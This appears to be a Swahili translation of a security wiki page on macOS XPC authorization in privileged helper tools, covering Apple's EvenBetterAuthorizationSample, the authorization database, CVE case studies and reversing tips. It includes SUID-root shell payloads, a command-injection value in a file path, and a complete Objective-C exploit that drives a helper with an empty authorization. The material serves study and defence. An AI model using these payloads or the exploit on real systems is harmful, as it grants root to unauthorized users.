# <span class="translation-source-anchor" id="macos-xpc-authorization"></span>Uidhinishaji wa XPC wa macOS

{{#include ../../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="xpc-authorization"></span>Uidhinishaji wa XPC

Apple pia hutoa njia nyingine ya kuthibitisha kama mchakato unaounganisha una **ruhusa ya kuita mbinu ya XPC iliyo wazi**.<sup>[[2]](#references)</sup>

Programu inapohitaji **kutekeleza vitendo kama mtumiaji mwenye mapendeleo ya juu**, badala ya kuiendesha programu kama mtumiaji mwenye mapendeleo ya juu, kwa kawaida husakinisha HelperTool kama huduma ya XPC inayoendeshwa kama root. Programu inaweza kuiita huduma hiyo ili itekeleze vitendo hivyo. Hata hivyo, programu inayoita huduma hiyo inapaswa kuwa na uidhinishaji wa kutosha.

### <span class="translation-source-anchor" id="shouldacceptnewconnection-always-yes"></span>ShouldAcceptNewConnection huwa inarudisha YES

Mfano unaweza kupatikana katika [EvenBetterAuthorizationSample](https://github.com/brenwell/EvenBetterAuthorizationSample). Katika `App/AppDelegate.m` inajaribu **kuunganisha** na **HelperTool**. Na katika `HelperTool/HelperTool.m`, chaguo la kukokotoa **`shouldAcceptNewConnection`** **halikagui** masharti yoyote kati ya yale yaliyoonyeshwa awali. Hurejesha YES kila wakati:<sup>[[1]](#references)</sup>

```objectivec
- (BOOL)listener:(NSXPCListener *)listener shouldAcceptNewConnection:(NSXPCConnection *)newConnection
    // Called by our XPC listener when a new connection comes in.  We configure the connection
    // with our protocol and ourselves as the main object.
{
    assert(listener == self.listener);
    #pragma unused(listener)
    assert(newConnection != nil);

    newConnection.exportedInterface = [NSXPCInterface interfaceWithProtocol:@protocol(HelperToolProtocol)];
    newConnection.exportedObject = self;
    [newConnection resume];

    return YES;
}
```

Kwa maelezo zaidi kuhusu jinsi ya kusanidi ukaguzi huu ipasavyo:


{{#ref}}
macos-xpc-connecting-process-check/
{{#endref}}

### <span class="translation-source-anchor" id="application-rights"></span>Haki za programu

Hata hivyo, **uidhinishaji fulani hufanyika mbinu ya HelperTool inapoitiwa**.

Chaguo la kukokotoa **`applicationDidFinishLaunching`** katika `App/AppDelegate.m` huunda rejeleo tupu la uidhinishaji baada ya programu kuanza. Hili linapaswa kufanikiwa kila wakati.\
Kisha, hujaribu **kuongeza baadhi ya haki** kwenye rejeleo hilo la uidhinishaji kwa kuita `setupAuthorizationRights`:

```objectivec
- (void)applicationDidFinishLaunching:(NSNotification *)note
{
    [...]
    err = AuthorizationCreate(NULL, NULL, 0, &self->_authRef);
    if (err == errAuthorizationSuccess) {
        err = AuthorizationMakeExternalForm(self->_authRef, &extForm);
    }
    if (err == errAuthorizationSuccess) {
        self.authorization = [[NSData alloc] initWithBytes:&extForm length:sizeof(extForm)];
    }
    assert(err == errAuthorizationSuccess);

    // If we successfully connected to Authorization Services, add definitions for our default
    // rights (unless they're already in the database).

    if (self->_authRef) {
        [Common setupAuthorizationRights:self->_authRef];
    }

    [self.window makeKeyAndOrderFront:self];
}
```

Chaguo la kukokotoa `setupAuthorizationRights` katika `Common/Common.m` huhifadhi haki za programu kwenye hifadhidata ya uidhinishaji `/var/db/auth.db`. Kumbuka kwamba huongeza tu haki ambazo bado hazipo kwenye hifadhidata:

```objectivec
+ (void)setupAuthorizationRights:(AuthorizationRef)authRef
    // See comment in header.
{
    assert(authRef != NULL);
    [Common enumerateRightsUsingBlock:^(NSString * authRightName, id authRightDefault, NSString * authRightDesc) {
        OSStatus    blockErr;

        // First get the right.  If we get back errAuthorizationDenied that means there's
        // no current definition, so we add our default one.

        blockErr = AuthorizationRightGet([authRightName UTF8String], NULL);
        if (blockErr == errAuthorizationDenied) {
            blockErr = AuthorizationRightSet(
                authRef,                                    // authRef
                [authRightName UTF8String],                 // rightName
                (__bridge CFTypeRef) authRightDefault,      // rightDefinition
                (__bridge CFStringRef) authRightDesc,       // descriptionKey
                NULL,                                       // bundle (NULL implies main bundle)
                CFSTR("Common")                             // localeTableName
            );
            assert(blockErr == errAuthorizationSuccess);
        } else {
            // A right already exists (err == noErr) or any other error occurs, we
            // assume that it has been set up in advance by the system administrator or
            // this is the second time we've run.  Either way, there's nothing more for
            // us to do.
        }
    }];
}
```

Chaguo la kukokotoa `enumerateRightsUsingBlock` ndilo linalotumika kupata ruhusa za programu, ambazo zimefafanuliwa katika `commandInfo`:

```objectivec
static NSString * kCommandKeyAuthRightName    = @"authRightName";
static NSString * kCommandKeyAuthRightDefault = @"authRightDefault";
static NSString * kCommandKeyAuthRightDesc    = @"authRightDescription";

+ (NSDictionary *)commandInfo
{
    static dispatch_once_t sOnceToken;
    static NSDictionary *  sCommandInfo;

    dispatch_once(&sOnceToken, ^{
        sCommandInfo = @{
            NSStringFromSelector(@selector(readLicenseKeyAuthorization:withReply:)) : @{
                kCommandKeyAuthRightName    : @"com.example.apple-samplecode.EBAS.readLicenseKey",
                kCommandKeyAuthRightDefault : @kAuthorizationRuleClassAllow,
                kCommandKeyAuthRightDesc    : NSLocalizedString(
                    @"EBAS is trying to read its license key.",
                    @"prompt shown when user is required to authorize to read the license key"
                )
            },
            NSStringFromSelector(@selector(writeLicenseKey:authorization:withReply:)) : @{
                kCommandKeyAuthRightName    : @"com.example.apple-samplecode.EBAS.writeLicenseKey",
                kCommandKeyAuthRightDefault : @kAuthorizationRuleAuthenticateAsAdmin,
                kCommandKeyAuthRightDesc    : NSLocalizedString(
                    @"EBAS is trying to write its license key.",
                    @"prompt shown when user is required to authorize to write the license key"
                )
            },
            NSStringFromSelector(@selector(bindToLowNumberPortAuthorization:withReply:)) : @{
                kCommandKeyAuthRightName    : @"com.example.apple-samplecode.EBAS.startWebService",
                kCommandKeyAuthRightDefault : @kAuthorizationRuleClassAllow,
                kCommandKeyAuthRightDesc    : NSLocalizedString(
                    @"EBAS is trying to start its web service.",
                    @"prompt shown when user is required to authorize to start the web service"
                )
            }
        };
    });
    return sCommandInfo;
}

+ (NSString *)authorizationRightForCommand:(SEL)command
    // See comment in header.
{
    return [self commandInfo][NSStringFromSelector(command)][kCommandKeyAuthRightName];
}

+ (void)enumerateRightsUsingBlock:(void (^)(NSString * authRightName, id authRightDefault, NSString * authRightDesc))block
    // Calls the supplied block with information about each known authorization right..
{
    [self.commandInfo enumerateKeysAndObjectsUsingBlock:^(id key, id obj, BOOL *stop) {
        #pragma unused(key)
        #pragma unused(stop)
        NSDictionary *  commandDict;
        NSString *      authRightName;
        id              authRightDefault;
        NSString *      authRightDesc;

        // If any of the following asserts fire it's likely that you've got a bug
        // in sCommandInfo.

        commandDict = (NSDictionary *) obj;
        assert([commandDict isKindOfClass:[NSDictionary class]]);

        authRightName = [commandDict objectForKey:kCommandKeyAuthRightName];
        assert([authRightName isKindOfClass:[NSString class]]);

        authRightDefault = [commandDict objectForKey:kCommandKeyAuthRightDefault];
        assert(authRightDefault != nil);

        authRightDesc = [commandDict objectForKey:kCommandKeyAuthRightDesc];
        assert([authRightDesc isKindOfClass:[NSString class]]);

        block(authRightName, authRightDefault, authRightDesc);
    }];
}
```

Hii inamaanisha kwamba mwishoni mwa mchakato huu, ruhusa zilizotangazwa ndani ya `commandInfo` zitahifadhiwa katika `/var/db/auth.db`. Kwa **kila mbinu** itakayohitaji **uthibitishaji**, hifadhidata huwa na **jina la ruhusa** na **`kCommandKeyAuthRightDefault`**. Hii ya mwisho **huonyesha ni nani anayeweza kupata haki hii**.<sup>[[1]](#references)</sup>

Kuna viwango tofauti vinavyoonyesha ni nani anayeweza kufikia haki fulani. Baadhi yake yamefafanuliwa katika [AuthorizationDB.h](https://github.com/aosm/Security/blob/master/Security/libsecurity_authorization/lib/AuthorizationDB.h) (unaweza kupata [yote hapa](https://www.dssw.co.uk/reference/authorization-rights/)), lakini kwa muhtasari:<sup>[[9]](#references)[[10]](#references)</sup>

<table><thead><tr><th width="284.3333333333333">Jina</th><th width="165">Thamani</th><th>Maelezo</th></tr></thead><tbody><tr><td><code>kAuthorizationRuleClassAllow</code></td><td><code>allow</code></td><td>Mtu yeyote</td></tr><tr><td><code>kAuthorizationRuleClassDeny</code></td><td><code>deny</code></td><td>Hakuna mtu</td></tr><tr><td><code>kAuthorizationRuleIsAdmin</code></td><td><code>is-admin</code></td><td>Mtumiaji wa sasa anahitaji kuwa msimamizi (ndani ya kikundi cha wasimamizi)</td></tr><tr><td><code>kAuthorizationRuleAuthenticateAsSessionUser</code></td><td><code>authenticate-session-owner</code></td><td>Mwombe mtumiaji ajithibitishe.</td></tr><tr><td><code>kAuthorizationRuleAuthenticateAsAdmin</code></td><td><code>authenticate-admin</code></td><td>Mwombe mtumiaji ajithibitishe. Anahitaji kuwa msimamizi (ndani ya kikundi cha wasimamizi)</td></tr><tr><td><code>kAuthorizationRightRule</code></td><td><code>rule</code></td><td>Bainisha sheria</td></tr><tr><td><code>kAuthorizationComment</code></td><td><code>comment</code></td><td>Bainisha maoni ya ziada upande wa kulia</td></tr></tbody></table>

### <span class="translation-source-anchor" id="rights-verification"></span>Uthibitishaji wa Haki

Katika `HelperTool/HelperTool.m`, chaguo la kukokotoa **`readLicenseKeyAuthorization`** hukagua kama mpigaji anaidhinishwa **kutekeleza mbinu hiyo** kwa kuita chaguo la kukokotoa **`checkAuthorization`**. Chaguo hili la kukokotoa hukagua kama **authData** iliyotumwa na mchakato unaopiga simu ina **muundo sahihi** , kisha hukagua **kinachohitajika ili kupata haki** ya kuita mbinu husika. Ikienda vizuri, **hitilafu iliyorejeshwa `error` itakuwa `nil`**:

```objectivec
- (NSError *)checkAuthorization:(NSData *)authData command:(SEL)command
{
    [...]

    // First check that authData looks reasonable.

    error = nil;
    if ( (authData == nil) || ([authData length] != sizeof(AuthorizationExternalForm)) ) {
        error = [NSError errorWithDomain:NSOSStatusErrorDomain code:paramErr userInfo:nil];
    }

    // Create an authorization ref from that the external form data contained within.

    if (error == nil) {
        err = AuthorizationCreateFromExternalForm([authData bytes], &authRef);

        // Authorize the right associated with the command.

        if (err == errAuthorizationSuccess) {
            AuthorizationItem   oneRight = { NULL, 0, NULL, 0 };
            AuthorizationRights rights   = { 1, &oneRight };

            oneRight.name = [[Common authorizationRightForCommand:command] UTF8String];
            assert(oneRight.name != NULL);

            err = AuthorizationCopyRights(
                authRef,
                &rights,
                NULL,
                kAuthorizationFlagExtendRights | kAuthorizationFlagInteractionAllowed,
                NULL
            );
        }
        if (err != errAuthorizationSuccess) {
            error = [NSError errorWithDomain:NSOSStatusErrorDomain code:err userInfo:nil];
        }
    }

    if (authRef != NULL) {
        junk = AuthorizationFree(authRef, 0);
        assert(junk == errAuthorizationSuccess);
    }

    return error;
}
```

Ili **kuangalia masharti ya kupata haki** ya kuita njia hiyo, `authorizationRightForCommand` hukagua kitu cha **`commandInfo`** kilichotajwa awali. Kisha huita **`AuthorizationCopyRights`** ili kuangalia **ikiwa mpigaji ana haki** za kuita chaguo hilo (kumbuka kwamba alama huruhusu mwingiliano na mtumiaji).<sup>[[1]](#references)[[3]](#references)</sup>

Katika hali hii, ili kuita chaguo la kukokotoa `readLicenseKeyAuthorization`, `kCommandKeyAuthRightDefault` imefafanuliwa kuwa `@kAuthorizationRuleClassAllow`. Kwa hivyo, **mtu yeyote anaweza kuliita**.

### <span class="translation-source-anchor" id="db-information"></span>Taarifa za DB

Ilitajwa kwamba taarifa hii huhifadhiwa katika `/var/db/auth.db`. Unaweza kuorodhesha sheria zote zilizohifadhiwa kwa kutumia:

```sql
sudo sqlite3 /var/db/auth.db
SELECT name FROM rules;
SELECT name FROM rules WHERE name LIKE '%safari%';
```

Kisha, unaweza kusoma ni nani anayeweza kufikia haki hiyo kwa kutumia:

```bash
security authorizationdb read com.apple.safaridriver.allow
```

### <span class="translation-source-anchor" id="permissive-rights"></span>Haki zinazoruhusu kwa upana

Unaweza kupata **usanidi wote wa ruhusa** [**hapa**](https://www.dssw.co.uk/reference/authorization-rights/), lakini michanganyiko ambayo haitahitaji mwingiliano wa mtumiaji ni:<sup>[[10]](#references)</sup>

1. **'thibitisha-mtumiaji': 'siyo'**
   - Huu ndio ufunguo wa moja kwa moja zaidi. Ukiwekwa kuwa `false`, hubainisha kwamba mtumiaji hahitaji kuthibitisha utambulisho wake ili kupata haki hii.
   - Hutumika **pamoja na mojawapo ya vipengele viwili vilivyo hapa chini, au kuonyesha kundi ambalo** mtumiaji lazima awe mwanachama wake.
2. **'allow-root': 'kweli'**
   - Ikiwa mtumiaji anatumia akaunti ya mtumiaji root (yenye ruhusa za juu), na ufunguo huu umewekwa kuwa `true`, mtumiaji root anaweza kupata haki hii bila uthibitishaji mwingine. Hata hivyo, kwa kawaida, kupata hadhi ya mtumiaji root tayari huhitaji uthibitishaji, kwa hivyo kwa watumiaji wengi hili si tukio la "kutohitaji uthibitishaji".
3. **'mmiliki-wa-kipindi': 'kweli'**
   - Ukiwekwa kuwa `true`, mmiliki wa kipindi (mtumiaji aliyeingia kwa sasa) atapata haki hii moja kwa moja. Hili linaweza kupita uthibitishaji wa ziada ikiwa mtumiaji tayari ameingia.
4. **'shared': 'true'**
   - Ufunguo huu hautoi haki bila uthibitishaji. Badala yake, ukiwekwa kuwa `true`, humaanisha kwamba baada ya haki kuthibitishwa, inaweza kushirikiwa na michakato mingi bila kila mmoja kuhitaji kuthibitisha tena. Lakini utoaji wa awali wa haki hiyo bado utahitaji uthibitishaji, isipokuwa ukiunganishwa na funguo nyingine kama vile `'authenticate-user': 'false'`.

Unaweza [**kutumia hati hii**](https://gist.github.com/carlospolop/96ecb9e385a4667b9e40b24e878652f9) kupata haki zinazovutia:

```bash
Rights with 'authenticate-user': 'false':
is-admin (admin), is-admin-nonshared (admin), is-appstore (_appstore), is-developer (_developer), is-lpadmin (_lpadmin), is-root (run as root), is-session-owner (session owner), is-webdeveloper (_webdeveloper), system-identity-write-self (session owner), system-install-iap-software (run as root), system-install-software-iap (run as root)

Rights with 'allow-root': 'true':
com-apple-aosnotification-findmymac-remove, com-apple-diskmanagement-reservekek, com-apple-openscripting-additions-send, com-apple-reportpanic-fixright, com-apple-servicemanagement-blesshelper, com-apple-xtype-fontmover-install, com-apple-xtype-fontmover-remove, com-apple-dt-instruments-process-analysis, com-apple-dt-instruments-process-kill, com-apple-pcastagentconfigd-wildcard, com-apple-trust-settings-admin, com-apple-wifivelocity, com-apple-wireless-diagnostics, is-root, system-install-iap-software, system-install-software, system-install-software-iap, system-preferences, system-preferences-accounts, system-preferences-datetime, system-preferences-energysaver, system-preferences-network, system-preferences-printing, system-preferences-security, system-preferences-sharing, system-preferences-softwareupdate, system-preferences-startupdisk, system-preferences-timemachine, system-print-operator, system-privilege-admin, system-services-networkextension-filtering, system-services-networkextension-vpn, system-services-systemconfiguration-network, system-sharepoints-wildcard

Rights with 'session-owner': 'true':
authenticate-session-owner, authenticate-session-owner-or-admin, authenticate-session-user, com-apple-safari-allow-apple-events-to-run-javascript, com-apple-safari-allow-javascript-in-smart-search-field, com-apple-safari-allow-unsigned-app-extensions, com-apple-safari-install-ephemeral-extensions, com-apple-safari-show-credit-card-numbers, com-apple-safari-show-passwords, com-apple-icloud-passwordreset, com-apple-icloud-passwordreset, is-session-owner, system-identity-write-self, use-login-window-ui
```

### <span class="translation-source-anchor" id="authorization-bypass-case-studies"></span>Uchunguzi wa Matukio ya Kukwepa Uidhinishaji

- **CVE-2025-65842 – Acustica Audio Aquarius HelperTool**: Huduma ya Mach yenye ruhusa za juu `com.acustica.HelperTool` hukubali kila muunganisho, na utaratibu wake wa `checkAuthorization:` huita `AuthorizationCopyRights(NULL, …)`, kwa hivyo blob yoyote yenye baiti 32 hupita. Kisha `executeCommand:authorization:withReply:` hupitisha mifuatano iliyotenganishwa kwa koma na kudhibitiwa na mshambuliaji kwa `NSTask` kama mtumiaji root, na hivyo kuruhusu mizigo kama vile:

```bash
"/bin/sh,-c,cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash"
```

tengeneza kwa urahisi shell ya SUID root. Maelezo katika [maandishi haya](https://almightysec.com/helpertool-xpc-service-local-privilege-escalation/).<sup>[[6]](#references)</sup>
- **CVE-2025-55076 – Plugin Alliance InstallationHelper**: Kisikilizaji hurudisha YES kila wakati na muundo uleule wa NULL `AuthorizationCopyRights` unaonekana katika `checkAuthorization:`. Mbinu ya `exchangeAppWithReply:` inaunganisha ingizo la mshambulizi kwenye mfuatano wa `system()` mara mbili, kwa hiyo kuingiza herufi maalum za shell katika `appPath` (kwa mfano `"/Applications/Test.app";chmod 4755 /tmp/rootbash;`) husababisha utekelezaji wa msimbo kama root kupitia huduma ya Mach `com.plugin-alliance.pa-installationhelper`. Maelezo zaidi [hapa](https://almightysec.com/Plugin-Alliance-HelperTool-XPC-Service-Local-Privilege-Escalation/).<sup>[[7]](#references)</sup>
- **CVE-2024-4395 – Jamf Compliance Editor helper**: Kuendesha ukaguzi huunda `/Library/LaunchDaemons/com.jamf.complianceeditor.helper.plist`, hufichua huduma ya Mach `com.jamf.complianceeditor.helper`, na hutoa `-executeScriptAt:arguments:then:` bila kuthibitisha `AuthorizationExternalForm` ya mpigaji au sahihi ya msimbo. Unyonyaji rahisi huunda marejeleo tupu kwa `AuthorizationCreate`, huunganisha kwa kutumia `[[NSXPCConnection alloc] initWithMachServiceName:options:NSXPCConnectionPrivileged]`, na kuita mbinu hiyo ili kutekeleza faili-bainari zozote kama root. Maelezo kamili ya uchanganuzi wa ndani (pamoja na PoC) katika [maandishi ya Mykola Grymalyuk](https://khronokernel.com/macos/2024/05/01/CVE-2024-4395.html).<sup>[[4]](#references)</sup>
- **CVE-2025-25251 – FortiClient Mac helper**: FortiClient Mac 7.0.0–7.0.14, 7.2.0–7.2.8 na 7.4.0–7.4.2 zilikubali ujumbe wa XPC ulioundwa mahususi na kufikishwa kwa helper yenye mapendeleo ambayo haikuwa na vizuizi vya uidhinishaji. Kwa kuwa helper iliitegemea `AuthorizationRef` yake yenyewe yenye mapendeleo, mtumiaji yeyote wa ndani aliyeweza kutuma ujumbe kwa huduma angeweza kuilazimisha kutekeleza mabadiliko ya usanidi au amri zozote kama root. Maelezo katika [muhtasari wa ushauri wa SentinelOne](https://www.sentinelone.com/vulnerability-database/cve-2025-25251/).<sup>[[5]](#references)</sup>

#### <span class="translation-source-anchor" id="rapid-triage-tips"></span>Vidokezo vya uchunguzi wa haraka

- Programu inapokuwa na kiolesura cha GUI na helper, linganisha mahitaji ya msimbo ya kila moja na uangalie kama `shouldAcceptNewConnection` hufunga kisikilizaji kwa `-setCodeSigningRequirement:` (au huthibitisha `SecCodeCopySigningInformation`). Ukosefu wa ukaguzi kwa kawaida husababisha hali za CWE-863 kama ilivyokuwa kwa Jamf. Huu hapa mfano wa haraka:

```bash
codesign --display --requirements - /Applications/Jamf\ Compliance\ Editor.app
```

- Linganisha kile helper *inachodhani* kinaidhinisha na kile mteja anachotoa. Unapochanganua, weka breki kwenye `AuthorizationCopyRights` na uthibitishe kuwa `AuthorizationRef` imetoka kwa `AuthorizationCreateFromExternalForm` (iliyotolewa na mteja) badala ya muktadha wa helper yenyewe wenye mapendeleo; la sivyo, huenda umepata muundo wa CWE-863 unaofanana na mifano iliyo hapo juu.

## <span class="translation-source-anchor" id="reversing-authorization"></span>Uchanganuzi wa Uidhinishaji

### <span class="translation-source-anchor" id="checking-if-evenbetterauthorization-is-used"></span>Kukagua kama EvenBetterAuthorization inatumika

Ukipata chaguo hili la kukokotoa: **`[HelperTool checkAuthorization:command:]`** , huenda mchakato unatumia mpangilio wa uidhinishaji uliotajwa awali:

<figure><img src="../../../../../images/image (42).png" alt=""><figcaption></figcaption></figure>

Ikiwa chaguo hili la kukokotoa linaita API kama vile `AuthorizationCreateFromExternalForm`, `authorizationRightForCommand`, `AuthorizationCopyRights`, na `AuthorizationFree`, linatumia muundo wa [**EvenBetterAuthorizationSample**](https://github.com/brenwell/EvenBetterAuthorizationSample/blob/e1052a1855d3a5e56db71df5f04e790bfd4389c4/HelperTool/HelperTool.m#L101-L154).

Kagua **`/var/db/auth.db`** kuona kama inawezekana kupata ruhusa za kuita kitendo fulani chenye mapendeleo bila mwingiliano wa mtumiaji.

### <span class="translation-source-anchor" id="protocol-communication"></span>Mawasiliano ya Itifaki

Kisha, unahitaji kupata muundo wa itifaki ili uweze kuanzisha mawasiliano na huduma ya XPC.

Kitendakazi **`shouldAcceptNewConnection`** huonyesha itifaki inayotolewa:

<figure><img src="../../../../../images/image (44).png" alt=""><figcaption></figcaption></figure>

Katika hali hii, tunacho kilekile kama katika EvenBetterAuthorizationSample, [**angalia mstari huu**](https://github.com/brenwell/EvenBetterAuthorizationSample/blob/e1052a1855d3a5e56db71df5f04e790bfd4389c4/HelperTool/HelperTool.m#L94).

Kwa kujua jina la itifaki inayotumika, inawezekana **kutupa ufafanuzi wa kichwa chake** kwa kutumia:

```bash
class-dump /Library/PrivilegedHelperTools/com.example.HelperTool

[...]
@protocol HelperToolProtocol
- (void)overrideProxySystemWithAuthorization:(NSData *)arg1 setting:(NSDictionary *)arg2 reply:(void (^)(NSError *))arg3;
- (void)revertProxySystemWithAuthorization:(NSData *)arg1 restore:(BOOL)arg2 reply:(void (^)(NSError *))arg3;
- (void)legacySetProxySystemPreferencesWithAuthorization:(NSData *)arg1 enabled:(BOOL)arg2 host:(NSString *)arg3 port:(NSString *)arg4 reply:(void (^)(NSError *, BOOL))arg5;
- (void)getVersionWithReply:(void (^)(NSString *))arg1;
- (void)connectWithEndpointReply:(void (^)(NSXPCListenerEndpoint *))arg1;
@end
[...]
```

Mwishowe, tunahitaji tu kujua **jina la Huduma ya Mach iliyowekwa wazi** ili kuanzisha mawasiliano nayo. Kuna njia kadhaa za kupata hili:

- Katika **`[HelperTool init]`** ambapo unaweza kuona Huduma ya Mach inayotumika:

<figure><img src="../../../../../images/image (41).png" alt=""><figcaption></figcaption></figure>

- Katika faili ya plist ya launchd:

```xml
cat /Library/LaunchDaemons/com.example.HelperTool.plist

[...]

	<key>MachServices</key>
	<dict>
		<key>com.example.HelperTool</key>
		<true/>
	</dict>
[...]
```

### <span class="translation-source-anchor" id="exploit-example"></span>Mfano wa Unyonyaji

Katika mfano huu vinaundwa:

- Ufafanuzi wa itifaki yenye vitendakazi
- Uidhinishaji tupu wa kutumia kuomba ufikiaji
- Muunganisho kwenye huduma ya XPC
- Wito wa kitendakazi ikiwa muunganisho ulifanikiwa

```objectivec
// gcc -framework Foundation -framework Security expl.m -o expl

#import <Foundation/Foundation.h>
#import <Security/Security.h>

// Define a unique service name for the XPC helper
static NSString* XPCServiceName = @"com.example.XPCHelper";

// Define the protocol for the helper tool
@protocol XPCHelperProtocol
- (void)applyProxyConfigWithAuthorization:(NSData *)authData settings:(NSDictionary *)settings reply:(void (^)(NSError *))callback;
- (void)resetProxyConfigWithAuthorization:(NSData *)authData restoreDefault:(BOOL)shouldRestore reply:(void (^)(NSError *))callback;
- (void)legacyConfigureProxyWithAuthorization:(NSData *)authData enabled:(BOOL)isEnabled host:(NSString *)hostAddress port:(NSString *)portNumber reply:(void (^)(NSError *, BOOL))callback;
- (void)fetchVersionWithReply:(void (^)(NSString *))callback;
- (void)establishConnectionWithReply:(void (^)(NSXPCListenerEndpoint *))callback;
@end

int main(void) {
    NSData *authData;
    OSStatus status;
    AuthorizationExternalForm authForm;
    AuthorizationRef authReference = {0};
    NSString *proxyAddress = @"127.0.0.1";
    NSString *proxyPort = @"4444";
    Boolean isProxyEnabled = true;

    // Create an empty authorization reference
    status = AuthorizationCreate(NULL, kAuthorizationEmptyEnvironment, kAuthorizationFlagDefaults, &authReference);
    const char* errorMsg = CFStringGetCStringPtr(SecCopyErrorMessageString(status, nil), kCFStringEncodingMacRoman);
    NSLog(@"OSStatus: %s", errorMsg);

    // Convert the authorization reference to an external form
    if (status == errAuthorizationSuccess) {
        status = AuthorizationMakeExternalForm(authReference, &authForm);
        errorMsg = CFStringGetCStringPtr(SecCopyErrorMessageString(status, nil), kCFStringEncodingMacRoman);
        NSLog(@"OSStatus: %s", errorMsg);
    }

    // Convert the external form to NSData for transmission
    if (status == errAuthorizationSuccess) {
        authData = [[NSData alloc] initWithBytes:&authForm length:sizeof(authForm)];
        errorMsg = CFStringGetCStringPtr(SecCopyErrorMessageString(status, nil), kCFStringEncodingMacRoman);
        NSLog(@"OSStatus: %s", errorMsg);
    }

    // Ensure the authorization was successful
    assert(status == errAuthorizationSuccess);

    // Establish an XPC connection
    NSString *serviceName = XPCServiceName;
    NSXPCConnection *xpcConnection = [[NSXPCConnection alloc] initWithMachServiceName:serviceName options:0x1000];
    NSXPCInterface *xpcInterface = [NSXPCInterface interfaceWithProtocol:@protocol(XPCHelperProtocol)];
    [xpcConnection setRemoteObjectInterface:xpcInterface];
    [xpcConnection resume];

    // Handle errors for the XPC connection
    id remoteProxy = [xpcConnection remoteObjectProxyWithErrorHandler:^(NSError *error) {
        NSLog(@"[-] Connection error");
        NSLog(@"[-] Error: %@", error);
    }];

    // Log the remote proxy and connection objects
    NSLog(@"Remote Proxy: %@", remoteProxy);
    NSLog(@"XPC Connection: %@", xpcConnection);

    // Use the legacy method to configure the proxy
    [remoteProxy legacyConfigureProxyWithAuthorization:authData enabled:isProxyEnabled host:proxyAddress port:proxyPort reply:^(NSError *error, BOOL success) {
        NSLog(@"Response: %@", error);
    }];

    // Allow some time for the operation to complete
    [NSThread sleepForTimeInterval:10.0f];

    NSLog(@"Finished!");
}
```

## <span class="translation-source-anchor" id="other-xpc-privilege-helpers-abused"></span>Visaidizi vingine vya upendeleo vya XPC vilivyotumiwa vibaya

- [https://blog.securelayer7.net/applied-endpointsecurity-framework-previlege-escalation/?utm_source=pocket_shared](https://blog.securelayer7.net/applied-endpointsecurity-framework-previlege-escalation/?utm_source=pocket_shared)<sup>[[8]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Apple Developer — EvenBetterAuthorizationSample](https://developer.apple.com/library/archive/samplecode/EvenBetterAuthorizationSample/Introduction/Intro.html) ([nakala kwenye GitHub](https://github.com/brenwell/EvenBetterAuthorizationSample))
- [2] [Apple Developer — Huduma za Uidhinishaji](https://developer.apple.com/documentation/security/authorization-services)
- [3] [Apple Developer — `AuthorizationCopyRights`](https://developer.apple.com/documentation/security/authorizationcopyrights(_:_:_:_:_:))
- [4] [CVE-2024-4395: Kupandisha Haki za Mtumiaji katika Jamf Compliance Editor](https://khronokernel.com/macos/2024/05/01/CVE-2024-4395.html)
- [5] [CVE-2025-25251: Hitilafu ya Kupandisha Haki za Mtumiaji katika FortiClient Mac](https://www.sentinelone.com/vulnerability-database/cve-2025-25251/)
- [6] [CVE-2025-65842 – Kupandisha Haki za Mtumiaji kwa Njia ya Karibu kupitia Huduma ya XPC ya Acustica Audio HelperTool katika Aquarius Desktop kwenye macOS](https://almightysec.com/helpertool-xpc-service-local-privilege-escalation/)
- [7] [CVE-2025-55076 – Kupandisha Haki za Mtumiaji kwa Njia ya Karibu kupitia Huduma ya XPC ya Plugin Alliance InstallationHelper](https://almightysec.com/Plugin-Alliance-HelperTool-XPC-Service-Local-Privilege-Escalation/)
- [8] [CVE-2019-8805: Kupandisha Haki za Mtumiaji katika mfumo wa Apple EndpointSecurity (SecureLayer7)](https://blog.securelayer7.net/applied-endpointsecurity-framework-previlege-escalation/?utm_source=pocket_shared)
- [9] [Chanzo Huria cha Apple — AuthorizationDB.h](https://github.com/aosm/Security/blob/master/Security/libsecurity_authorization/lib/AuthorizationDB.h)
- [10] [Rejeleo la Haki za Uidhinishaji (dssw.co.uk)](https://www.dssw.co.uk/reference/authorization-rights/)

{{#include ../../../../../banners/hacktricks-training.md}}
